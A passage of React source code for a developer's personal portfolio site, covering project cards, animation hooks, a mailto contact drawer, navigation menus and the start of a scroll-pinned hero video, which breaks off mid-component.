import { useState, useEffect, useRef } from "react";
import { BrowserRouter as Router, Routes, Route, Link, useLocation } from "react-router-dom";
import BlogList from "./blog/BlogList";
import BlogPost from "./blog/BlogPost";
import CaseStudyPost from "./blog/CaseStudyPost";
import BLOG_POSTS from "./blog/blogData";
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

const aqibPhoto = "/MY%20pfp.png";

// â”€â”€â”€ DATA â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
const ROLES = [
  "Code.",
  "AI.",
  "Automation."
];
// Each card shows `image` at rest and swaps to `video` on hover. Both files
// live in /public. `href` is where the card links to.
const PROJECTS = [
  {
    id: "01",
    title: "SOCAN",
    category: "Music",
    type: "Non-Profit Website",
    image: "/socan.webp",
    video: "/socan.mp4",
    href: "https://www.socan.com/",
  },
  {
    id: "02",
    title: "VALIDSOFT",
    category: "Marketing",
    type: "Website",
    image: "/validsoft-600x720.webp",
    video: "/validsoft.mp4",
    href: "https://www.validsoft.com/",
  },
  {
    id: "03",
    title: "UNILOCK",
    category: "Construction",
    type: "Product website",
    image: "/unilock_3.webp",
    video: "/unilock_4.mp4",
    href: "https://unilock.com/",
  },
  {
    id: "04",
    title: "FRANCHISE BOSTON",
    category: "Restaurant",
    type: "Microsite",
    image: "/franchise-boston.webp",
    video: "/franchise-boston.mp4",
    href: "https://www.ownabostons.com/",
  },
  {
    id: "05",
    title: "BASE1",
    category: "Marketing",
    type: "Website",
    image: "/baseone-prev-img-1.webp",
    video: "/base1.mp4",
    href: "https://baseone.uk/",
  },
  {
    id: "06",
    title: "STEELFIRE",
    category: "Industrial & Manufacturing",
    type: "Product website",
    image: "/steelfire.webp",
    video: "/steelfire.mp4",
    href: "https://www.steelfire.com/",
  },
];

const STATS = [
  { val: "50+", label: "Projects" }, { val: "2+yr", label: "Experience" },
  { val: "3", label: "Continents" }, { val: "100%", label: "Remote" },
];

const TECHNOLOGY_MENU = {
    title: "Technologies",
    layout: [
      [
        { heading: "Technology Stack", items: ["Simple", "Middle", "Enterprise"] },
        { heading: "Backend", items: ["Python", "Node", "Laravel", "PHP"], pill: "6+ technologies" },
      ],
      [
        { heading: "Digital Design", items: ["Figma", "Photoshop", "Illustrator", "Framer"] },
        { heading: "DevOps", items: ["AWS", "Firebase", "GCP", "Azure"], pill: "6+ technologies" },
      ],
      [
        { heading: "Frontend", items: ["React", "Angular", "Vue.js", "Flutter"], pill: "6+ technologies" },
        { heading: "Database", items: [] },
        { heading: "Cloud", items: [] },
        { heading: "Mobile Apps", items: [] },
      ],
    ].map(col => col.map(block => ({ ...block, items: block.items.map(label => ({ label, href: "#our-technologies" })) }))),
};

// â”€â”€â”€ HOOKS â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function useTypewriter(words) {
  const [text, setText] = useState("");
  const [wi, setWi] = useState(0);
  const [ci, setCi] = useState(0);
  const [del, setDel] = useState(false);
  useEffect(() => {
    const w = words[wi];
    const isFinished = !del && ci === w.length;
    const delay = isFinished ? 1600 : del ? 42 : 88;
    const t = setTimeout(() => {
      if (!del) {
        if (ci < w.length) { setText(w.slice(0, ci + 1)); setCi(c => c + 1); }
        else setDel(true);
      } else if (ci > 0) {
        setText(w.slice(0, ci - 1)); setCi(c => c - 1);
      } else {
        setDel(false); setWi(i => (i + 1) % words.length);
      }
    }, delay);
    return () => clearTimeout(t);
  }, [ci, del, wi, words]);
  return text;
}

function useInView(threshold = 0.1) {
  const ref = useRef(null);
  const [inView, setInView] = useState(false);
  useEffect(() => {
    const obs = new IntersectionObserver(
      ([e]) => { if (e.isIntersecting) setInView(true); },
      { threshold }
    );
    if (ref.current) obs.observe(ref.current);
    return () => obs.disconnect();
  }, [threshold]);
  return [ref, inView];
}

function useMouse() {
  const [pos, setPos] = useState({ x: -300, y: -300 });
  useEffect(() => {
    const h = e => setPos({ x: e.clientX, y: e.clientY });
    window.addEventListener("mousemove", h);
    return () => window.removeEventListener("mousemove", h);
  }, []);
  return pos;
}

// One state update per animation frame â€” raw scroll events fire far more often
// than the screen repaints, and re-rendering on every one of them is what makes
// scroll-linked animation stutter.
function useScrollY() {
  const [y, setY] = useState(0);
  useEffect(() => {
    let raf = 0;
    const h = () => {
      if (raf) return;
      raf = requestAnimationFrame(() => { raf = 0; setY(window.scrollY); });
    };
    window.addEventListener("scroll", h, { passive: true });
    return () => { window.removeEventListener("scroll", h); cancelAnimationFrame(raf); };
  }, []);
  return y;
}

function useIsMobile() {
  const [m, setM] = useState(false);
  useEffect(() => {
    const check = () => setM(window.innerWidth < 768);
    check();
    window.addEventListener("resize", check);
    return () => window.removeEventListener("resize", check);
  }, []);
  return m;
}

// â”€â”€â”€ CURSOR â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function Cursor({ pos, isMobile }) {
  const [trail, setTrail] = useState({ x: pos.x, y: pos.y });
  useEffect(() => {
    let raf;
    const lerp = () => {
      setTrail(t => ({ x: t.x + (pos.x - t.x) * 0.1, y: t.y + (pos.y - t.y) * 0.1 }));
      raf = requestAnimationFrame(lerp);
    };
    raf = requestAnimationFrame(lerp);
    return () => cancelAnimationFrame(raf);
  }, [pos]);

  if (isMobile) return null;
  return (
    <>
      <div style={{
        position: "fixed", left: pos.x - 4, top: pos.y - 4,
        width: 8, height: 8, borderRadius: "50%",
        background: "#eef2f6", pointerEvents: "none", zIndex: 9999,
      }} />
      <div style={{
        position: "fixed", left: trail.x - 20, top: trail.y - 20,
        width: 40, height: 40, borderRadius: "50%",
        border: "1px solid rgba(255,255,255,0.35)",
        pointerEvents: "none", zIndex: 9998,
      }} />
    </>
  );
}

// â”€â”€â”€ FLOATING CONTACT â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function ContactDrawer({ side, onClose }) {
  const [form, setForm] = useState({ name: "", phone: "", email: "", message: "" });

  const submit = e => {
    e.preventDefault();
    const subject = encodeURIComponent(`New project inquiry from ${form.name || "website visitor"}`);
    const body = encodeURIComponent(
      `Name: ${form.name}\nPhone: ${form.phone}\nEmail: ${form.email}\n\nMessage:\n${form.message}`
    );
    window.location.href = `mailto:Aqibfahraz@gmail.com?subject=${subject}&body=${body}`;
  };

  const fieldStyle = {
    width: "100%", border: 0, borderBottom: "1px solid rgba(2,6,10,0.35)",
    padding: "12px 0 10px", outline: "none", background: "transparent",
    color: "#747474", fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: "clamp(22px,2.2vw,32px)",
  };

  return (
    <div role="dialog" aria-modal="true" aria-label="Contact form" style={{ position: "fixed", inset: 0, zIndex: 1000 }}>
      <button aria-label="Close contact form" onClick={onClose} style={{
        position: "absolute", inset: 0, width: "100%", height: "100%", border: 0,
        background: "rgba(2,6,10,0.56)", backdropFilter: "blur(12px)", cursor: "pointer",
      }} />
      <form onSubmit={submit} style={{
        position: "absolute", top: 0, bottom: 0, [side]: 0,
        width: "min(68vw, 1050px)", maxWidth: "100%", height: "100dvh", overflow: "hidden",
        boxSizing: "border-box", background: "#f5f5f3", color: "#02060a", padding: "clamp(20px,3.2vw,46px) clamp(24px,6vw,110px)",
        boxShadow: "0 0 80px rgba(0,0,0,0.28)", animation: `${side === "right" ? "drawerRight" : "drawerLeft"} 0.45s cubic-bezier(.22,1,.36,1) both`,
      }}>
        <div style={{ display: "flex", justifyContent: "space-between", alignItems: "flex-start", marginBottom: "clamp(18px,3.5vw,42px)" }}>
          <div style={{ fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: "clamp(21px,2.3vw,32px)", lineHeight: 1.05, letterSpacing: "-0.04em" }}>
            START SIMPLE -<br />JUST WRITE TO US
          </div>
          <button type="button" onClick={onClose} style={{ border: 0, background: "none", fontFamily: "'Space Mono',monospace", fontSize: 12, cursor: "pointer", color: "#02060a" }}>
            CLOSE <span style={{ fontSize: 20, verticalAlign: "-2px" }}>x</span>
          </button>
        </div>
        <label style={{ display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 14, marginBottom: "clamp(10px,1.5vw,18px)" }}>
          (Name)
          <input required value={form.name} onChange={e => setForm({ ...form, name: e.target.value })} style={fieldStyle} autoFocus />
        </label>
        <label style={{ display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 14, marginBottom: "clamp(10px,1.5vw,18px)" }}>
          (Phone)*
          <input required value={form.phone} onChange={e => setForm({ ...form, phone: e.target.value })} style={fieldStyle} inputMode="tel" />
        </label>
        <label style={{ display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 14, marginBottom: "clamp(10px,1.5vw,18px)" }}>
          (Email)
          <input required type="email" value={form.email} onChange={e => setForm({ ...form, email: e.target.value })} style={fieldStyle} />
        </label>
        <label style={{ display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 14 }}>
          (Your Message)
          <textarea required value={form.message} onChange={e => setForm({ ...form, message: e.target.value })} style={{ ...fieldStyle, minHeight: "clamp(58px,8vh,96px)", resize: "none" }} />
        </label>
        <div style={{ display: "flex", alignItems: "center", gap: 10, marginTop: "clamp(14px,2.5vh,28px)" }}>
          <button type="submit" style={{ border: 0, borderRadius: 999, background: "#02060a", color: "#fff", padding: "17px 34px", fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 16, fontWeight: 700, cursor: "pointer" }}>SEND MESSAGE</button>
          <button type="button" onClick={onClose} aria-label="Close contact form" style={{ width: 52, height: 52, border: 0, borderRadius: "50%", background: "#02060a", color: "#fff", fontSize: 26, cursor: "pointer" }}>x</button>
        </div>
      </form>
    </div>
  );
}

function FloatingContact({ onOpenContact }) {
  const btnStyle = {
    display: "flex", alignItems: "center", justifyContent: "center",
    width: "clamp(44px,6vw,52px)", height: "clamp(44px,6vw,52px)",
    borderRadius: "50%", background: "#eef2f6",
    border: "1px solid rgba(255,255,255,0.14)", color: "#02060a",
    textDecoration: "none", transition: "all 0.25s ease",
  };
  return (
    <div style={{
      position: "fixed", right: "clamp(16px,3vw,28px)", bottom: "clamp(16px,3vw,28px)",
      zIndex: 400, display: "flex", flexDirection: "column", gap: 12,
    }}>
      <button type="button" aria-label="Start a conversation" style={{ ...btnStyle, border: btnStyle.border, cursor: "pointer" }} onClick={() => onOpenContact("right")}
        onMouseEnter={e => { e.currentTarget.style.background = "#12161a"; e.currentTarget.style.color = "#eef2f6"; }}
        onMouseLeave={e => { e.currentTarget.style.background = "#eef2f6"; e.currentTarget.style.color = "#02060a"; }}
      >
        <svg width="19" height="19" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8">
          <path d="M12 2C6.48 2 2 5.94 2 10.8c0 2.78 1.47 5.26 3.76 6.87-.13 1.13-.5 2.5-1.23 3.86 1.61-.29 3.16-.98 4.34-1.85 1.01.28 2.08.42 3.13.42 5.52 0 10-3.94 10-8.8S17.52 2 12 2z" strokeLinejoin="round" />
          <circle cx="8" cy="10.8" r="1" fill="currentColor" stroke="none" />
          <circle cx="12" cy="10.8" r="1" fill="currentColor" stroke="none" />
          <circle cx="16" cy="10.8" r="1" fill="currentColor" stroke="none" />
        </svg>
      </button>
      <button type="button" aria-label="Email Aqib Faraz" style={{ ...btnStyle, border: btnStyle.border, cursor: "pointer" }} onClick={() => onOpenContact("right")}
        onMouseEnter={e => { e.currentTarget.style.background = "#12161a"; e.currentTarget.style.color = "#eef2f6"; }}
        onMouseLeave={e => { e.currentTarget.style.background = "#eef2f6"; e.currentTarget.style.color = "#02060a"; }}
      >
        <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor">
          <path d="M6.62 10.79a15.05 15.05 0 006.59 6.59l2.2-2.2a1 1 0 011.01-.24c1.12.37 2.33.57 3.58.57a1 1 0 011 1V20a1 1 0 01-1 1C10.61 21 3 13.39 3 4a1 1 0 011-1h3.5a1 1 0 011 1c0 1.25.2 2.46.57 3.58a1 1 0 01-.25 1.01l-2.2 2.2z" />
        </svg>
      </button>
    </div>
  );
}

// â”€â”€â”€ NAV DROPDOWN â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Reusable mega-menu: [title + description | divider | N-column grid | dark
// featured-project panel]. Same shell for Work/Stack/Blog â€” only `menu` differs.
function NavDropdown({ menu }) {
  const [show, setShow] = useState(false);
  useEffect(() => {
    const raf = requestAnimationFrame(() => setShow(true));
    return () => cancelAnimationFrame(raf);
  }, []);

  return (
    <div style={{
      position: "fixed", top: 64, left: 0, right: 0, zIndex: 501,
      padding: "0 clamp(20px,5vw,60px) 20px", pointerEvents: "none",
    }}>
      <div style={{
        background: "#fff", borderRadius: 10, overflow: "hidden",
        display: "flex", boxShadow: "0 30px 70px rgba(0,0,0,0.5)",
        maxWidth: 1240, margin: "0 auto", pointerEvents: "auto",
        opacity: show ? 1 : 0, transform: show ? "translateY(0)" : "translateY(-10px)",
        transition: "opacity 0.3s ease, transform 0.3s ease",
      }}>
        {/* Sidebar */}
        <div style={{
          width: "clamp(200px,18vw,260px)", flexShrink: 0,
          padding: "clamp(28px,3.5vw,44px) clamp(20px,2.5vw,32px)",
          display: "flex", flexDirection: "column", justifyContent: "space-between",
          minHeight: 340,
        }}>
          <div style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
            fontSize: "clamp(22px,2.4vw,28px)", letterSpacing: "0.02em",
            textTransform: "uppercase", color: "#02060a",
          }}>{menu.title}</div>
          <p style={{
            margin: 0, fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 14,
            lineHeight: 1.55, color: "rgba(2,6,10,0.6)", maxWidth: 190,
          }}>{menu.description}</p>
        </div>

        {/* Divider */}
        <div style={{ width: 1, background: "rgba(2,6,10,0.1)", margin: "32px 0", flexShrink: 0 }} />

        {/* Columns */}
        <div style={{
          flex: 1, padding: "clamp(28px,3.5vw,44px) clamp(24px,3vw,40px)",
          display: "grid", gridTemplateColumns: "repeat(3,minmax(140px,1fr))",
          gap: "36px 32px", alignContent: "start",
        }}>
          {/* menu.layout is column-major (each column stacks its own blocks);
             menu.columns is a flat list, one block per column â€” normalize both to the same shape */}
          {(menu.layout || menu.columns.map(col => [col])).map((column, ci) => (
            <div key={ci} style={{ display: "flex", flexDirection: "column", gap: 26 }}>
              {column.map((block, bi) => (
                <div key={bi}>
                  {block.items.length > 0 && block.heading && (
                    <a href={menu.title === "Services" ? "#services" : menu.title === "Technologies" ? "#our-technologies" : "#work-proud"} style={{
                      display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700, fontSize: 11,
                      letterSpacing: "0.08em", textTransform: "uppercase",
                      color: "rgba(2,6,10,0.35)", marginBottom: 14, textDecoration: "none",
                      transition: "color 0.2s",
                    }}
                      onMouseEnter={e => e.currentTarget.style.color = "#02060a"}
                      onMouseLeave={e => e.currentTarget.style.color = "rgba(2,6,10,0.35)"}
                    >{block.heading}</a>
                  )}
                  {block.items.length === 0 ? (
                    <a href="#our-technologies" style={{
                      display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
                      fontSize: 16, letterSpacing: "0.01em", textTransform: "uppercase",
                      color: "#02060a", textDecoration: "none", transition: "opacity 0.2s",
                    }}
                      onMouseEnter={e => e.currentTarget.style.opacity = "0.55"}
                      onMouseLeave={e => e.currentTarget.style.opacity = "1"}
                    >{block.heading}</a>
                  ) : (
                    <>
                      <div style={{ display: "flex", flexDirection: "column", gap: 18 }}>
                        {block.items.map(it => (
                          <a key={it.label} href={it.href} style={{
                            display: "flex", alignItems: "flex-start", gap: 10,
                            paddingLeft: block.heading ? 0 : 15,
                            fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 14,
                            fontWeight: 500, letterSpacing: "0.02em", textTransform: "uppercase",
                            color: "#02060a", textDecoration: "none", lineHeight: 1.3,
                            transition: "opacity 0.2s",
                          }}
                            onMouseEnter={e => e.currentTarget.style.opacity = "0.55"}
                            onMouseLeave={e => e.currentTarget.style.opacity = "1"}
                          >
                            {block.heading && (
                              <span style={{
                                width: 5, height: 5, borderRadius: "50%", marginTop: 6,
                                border: "1px solid rgba(2,6,10,0.4)", flexShrink: 0,
                              }} />
                            )}
                            {it.label}
                          </a>
                        ))}
                      </div>
                      {block.pill && (
                        <span style={{
                          display: "inline-block", marginTop: 14,
                          fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 11, fontWeight: 500,
                          color: "rgba(2,6,10,0.55)", background: "rgba(2,6,10,0.06)",
                          borderRadius: 999, padding: "5px 12px",
                        }}>{block.pill}</span>
                      )}
                    </>
                  )}
                </div>
              ))}
            </div>
          ))}
        </div>

        {/* Featured project panel */}
        <div style={{
          width: "clamp(200px,19vw,270px)", flexShrink: 0,
          background: "#333", padding: "clamp(20px,2.5vw,28px)",
          display: "flex", flexDirection: "column", gap: 16,
        }}>
          <div style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700, fontSize: 15,
            letterSpacing: "0.02em", textTransform: "uppercase", color: "#eef2f6",
          }}>New Project</div>
          <div style={{
            aspectRatio: "1 / 1", borderRadius: 6, overflow: "hidden", background: "#1a1a1a",
          }}>
            <img src="/new%20projects.jpg" alt="Latest project preview" style={{
              width: "100%", height: "100%", objectFit: "cover", display: "block",
            }} />
          </div>
        </div>
      </div>
    </div>
  );
}

// â”€â”€â”€ NAV â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
const NAV_LINKS = [
  { label: "Portfolio", href: "#work-proud" },
  { label: "Services", href: "#services" },
  { label: "Technologies", href: "#our-technologies" },
  { label: "FAQ", href: "#faq" },
];

function Nav({ scrollY, isMobile, onOpenContact }) {
  const [open, setOpen] = useState(false);
  const compactViewport = isMobile || (typeof window !== "undefined" && window.innerWidth <= 1024);
  const tabletViewport = !isMobile && compactViewport;
  const solid = scrollY > 50;

  const linkStyle = {
    display: "flex", alignItems: "center", gap: 4,
    fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 13,
    fontWeight: 600, letterSpacing: "0.01em",
    color: "rgba(255,255,255,0.5)", textDecoration: "none",
    background: "none", border: "none", cursor: "pointer", padding: 0,
    transition: "color 0.2s",
  };

  return (
    <div>
      <nav style={{
        // At the top it's a plain full-width bar; once scrolled it lifts into a
        // floating rounded capsule inset from the edges.
        position: "fixed", zIndex: 500,
        top: solid ? "clamp(8px,1vw,16px)" : 0,
        left: solid ? "clamp(10px,1.6vw,28px)" : 0,
        right: solid ? "clamp(10px,1.6vw,28px)" : 0,
        height: 64, display: "flex", alignItems: "center",
        justifyContent: "space-between",
        padding: solid
          ? "0 clamp(16px,2.4vw,34px)"
          : "0 clamp(20px,5vw,60px)",
        // frosted glass rather than a solid fill
        background: solid ? "rgba(255,255,255,0.06)" : "transparent",
        backdropFilter: solid ? "blur(22px) saturate(160%)" : "none",
        WebkitBackdropFilter: solid ? "blur(22px) saturate(160%)" : "none",
        borderRadius: solid ? 999 : 0,
        border: solid ? "1px solid rgba(255,255,255,0.14)" : "1px solid transparent",
        boxShadow: solid ? "0 14px 40px rgba(0,0,0,0.35)" : "none",
        opacity: compactViewport && scrollY > 30 ? 0 : 1,
        pointerEvents: compactViewport && scrollY > 30 ? "none" : "auto",
        transition: "all 0.45s cubic-bezier(0.25,1,0.5,1)",
      }}>
        {/* Personal name lockup */}
        <a href="/" style={{
          display: "inline-block", textDecoration: "none", color: "#eef2f6",
          fontFamily: "'Plus Jakarta Sans',sans-serif", lineHeight: 1,
        }}>
          <span style={{
            display: "block", fontSize: 17, fontWeight: 800, letterSpacing: "-0.02em",
          }}>Aqib Faraz</span>
        </a>

        {!compactViewport && (
          <div style={{ display: "flex", gap: "clamp(14px,2.5vw,36px)", alignItems: "center" }}>
            {NAV_LINKS.map(({ label, href }) => {
              const style = {
                ...linkStyle,
                color: "rgba(255,255,255,0.5)",
              };
              return <a key={label} href={href} style={style}
                onMouseOver={e => e.currentTarget.style.color = "#eef2f6"}
                onMouseOut={e => e.currentTarget.style.color = "rgba(255,255,255,0.5)"}
              >{label}</a>;
            })}
            <a href="/blog" style={linkStyle}
              onMouseOver={e => e.currentTarget.style.color = "#eef2f6"}
              onMouseOut={e => e.currentTarget.style.color = "rgba(255,255,255,0.5)"}
            >Blog</a>
          </div>
        )}

        {!compactViewport && (
          <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
            <button type="button" onClick={() => onOpenContact("right")} style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 13,
              fontWeight: 700, letterSpacing: "0.01em",
              color: "#02060a", background: "#eef2f6", borderRadius: 999,
              padding: "10px 22px", border: 0, cursor: "pointer",
              transition: "opacity 0.2s",
            }}
              onMouseEnter={e => e.currentTarget.style.opacity = "0.8"}
              onMouseLeave={e => e.currentTarget.style.opacity = "1"}
            >Let's Talk</button>
            <a href="#become-client" aria-label="Go to contact" style={{
              display: "flex", alignItems: "center", justifyContent: "center",
              width: 36, height: 36, borderRadius: "50%",
              border: "1px solid rgba(255,255,255,0.22)", color: "#eef2f6", flexShrink: 0,
              transition: "all 0.25s ease",
            }}
              onMouseEnter={e => { e.currentTarget.style.background = "#eef2f6"; e.currentTarget.style.color = "#02060a"; }}
              onMouseLeave={e => { e.currentTarget.style.background = "transparent"; e.currentTarget.style.color = "#eef2f6"; }}
            >
              <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <path d="M19 12H5M11 6l-6 6 6 6" strokeLinecap="round" strokeLinejoin="round" />
              </svg>
            </a>
          </div>
        )}

        {compactViewport && (
          <button type="button" onClick={() => setOpen(o => !o)} aria-label={open ? "Close menu" : "Open menu"} style={{
            width: 42, height: 38, display: "grid", placeItems: "center",
            padding: 0, border: 0, background: "transparent", color: "#eef2f6", cursor: "pointer",
          }}>
            <span style={{ display: "flex", flexDirection: "column", gap: 5 }}>
              <span style={{ width: 25, height: 1.5, background: "currentColor", transform: open ? "translateY(3.25px) rotate(45deg)" : "none", transition: "transform 0.25s ease" }} />
              <span style={{ width: 25, height: 1.5, background: "currentColor", transform: open ? "translateY(-3.25px) rotate(-45deg)" : "none", transition: "transform 0.25s ease" }} />
            </span>
          </button>
        )}

      </nav>

      {compactViewport && scrollY > 30 && <div style={{
        position: "fixed", zIndex: 700,
        left: tabletViewport ? 24 : "clamp(6px,1.5vw,16px)",
        right: tabletViewport ? 24 : "clamp(6px,1.5vw,16px)",
        bottom: tabletViewport ? 16 : 10,
        display: "flex", justifyContent: "center", gap: 16,
        padding: "7px 0", border: "1px solid rgba(255,255,255,0.12)",
        borderRadius: 999, background: "rgba(18,18,18,0.35)",
        backdropFilter: "blur(18px)", boxShadow: "0 -8px 24px rgba(0,0,0,.18)",
      }}>
        <button onClick={() => setOpen(o => !o)} aria-label="Toggle menu" style={{ width: 54, height: 38, border: 0, borderRadius: 999, background: "transparent", color: "#f3f3f3", display: "grid", placeItems: "center", cursor: "pointer" }}>
          <span style={{ display: "flex", flexDirection: "column", gap: 5 }}><span style={{ width: 22, height: 1.5, background: "currentColor", transform: open ? "translateY(3.25px) rotate(45deg)" : "none", transition: "transform 0.25s ease" }} /><span style={{ width: 22, height: 1.5, background: "currentColor", transform: open ? "translateY(-3.25px) rotate(-45deg)" : "none", transition: "transform 0.25s ease" }} /></span>
        </button>
        <a href="mailto:Aqibfahraz@gmail.com" aria-label="Email Aqib Faraz" style={{ width: 54, height: 38, borderRadius: 999, display: "grid", placeItems: "center", color: "#f3f3f3" }}><svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8"><rect x="3" y="5" width="18" height="14" rx="2" /><path d="m4 7 8 6 8-6" /></svg></a>
      </div>}

      {compactViewport && open && (
        <div style={{
          position: "fixed", top: scrollY > 30 ? 18 : 70, left: "clamp(8px,3vw,24px)", right: "clamp(8px,3vw,24px)", bottom: scrollY > 30 ? 70 : 18, zIndex: 800,
          background: "#f5f5f3", borderRadius: 6,
          padding: "24px clamp(22px,6vw,44px) 26px",
          boxShadow: "0 20px 60px rgba(0,0,0,0.42)",
        }}>
          {NAV_LINKS.map(({ label, href }) => (
            <a key={label} href={href || "#contact"} onClick={() => setOpen(false)} style={{
              display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif",
              fontSize: 15, fontWeight: 600,
              color: "#111", textDecoration: "none",
              padding: "18px 0", borderBottom: "1px solid rgba(0,0,0,0.1)",
            }}>{label}</a>
          ))}
          <a href="/blog" onClick={() => setOpen(false)} style={{
            display: "block", fontFamily: "'Plus Jakarta Sans',sans-serif",
            fontSize: 15, fontWeight: 600,
            color: "#111", textDecoration: "none",
            padding: "18px 0", borderBottom: "1px solid rgba(0,0,0,0.1)",
          }}>Blog</a>
          <button type="button" onClick={() => onOpenContact("right")} style={{
            display: "inline-block", marginTop: 20,
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 13, fontWeight: 700,
            color: "#fff", background: "#02060a", borderRadius: 999,
            padding: "12px 26px", border: 0, cursor: "pointer",
          }}>Let's Talk</button>
        </div>
      )}
    </div>
  );
}

// â”€â”€â”€ HERO â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function Hero({ isMobile, scrollY }) {
  const typed = useTypewriter(ROLES);
  const [vis, setVis] = useState(false);
  const [videoHov, setVideoHov] = useState(false);
  const [videoMuted, setVideoMuted] = useState(true);
  const heroVideoRef = useRef(null);
  const [showProfilePhoto, setShowProfilePhoto] = useState(false);
  const [isNarrowDesktop, setIsNarrowDesktop] = useState(false);
  useEffect(() => {
    const check = () => {
      setShowProfilePhoto(window.innerWidth >= 1366);
      setIsNarrowDesktop(window.innerWidth < 1366);
    };
    check();
    window.addEventListener("resize", check);
    return () => window.removeEventListener("resize", check);
  }, []);
  // â”€â”€ Pinned scroll-scrub video â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
  // The hero stays pinned (sticky) for GROW_LENGTH + HOLD_LENGTH px of
  // scrolling. During that stretch the page appears frozen:
  //   Â· first GROW_LENGTH px  â€” scroll drives the video from its small slot
  //                             up to fullscreen
  //   Â· next  HOLD_LENGTH px  â€” video sits fullscreen so it can actually be
  //                             watched before the page moves on
  // Past the pin, the hero unsticks and the next section scrolls up normally.
  // Scrolling back up runs it in reverse â€” everything is derived from scrollY
  // with no transition, so it tracks the scroll exactly.
  const GROW_LENGTH = 800, HOLD_LENGTH = 600;
  const PIN_LENGTH = GROW_LENGTH + HOLD_LENGTH;
  const progress = isMobile ? 0 : Math.min(Math.max(scrollY / GROW_LENGTH, 0), 1);
  const pinDone = scrollY > PIN_LENGTH;

  // Measure the resting slot once (and on resize) â€” never during scroll.
  const videoSlotRef = useRef(null);
  const [slot, setSlot] = useState(null);
  useEffect(() => {
    if (isMobile) return;
    const measure = () => {
      const el = videoSlotRef.current;
      if (!el) return;
      const r = el.getBoundingClientRect();
      // The hero is sticky, so the slot holds its viewport position for the
      // whole pin â€” no scroll offset to add there. Only once the pin is over
      // does the hero scroll away, so add that part back. (Measuring mid-pin
      // and adding scrollY was what pushed the video off its slot on resize.)
      const scrolledPastPin = Math.max(0, window.scrollY - PIN_LENGTH);
      setSlot({
        w: Math.round(r.width),
        h: Math.round(r.height),
        top: Math.round(r.top + scrolledPastPin),
        left: Math.round(r.left),
      });
    };
    measure();
    window.addEventListener("resize", measure);
    return () => window.removeEventListener("resize", measure);
  }, [isMobile]);

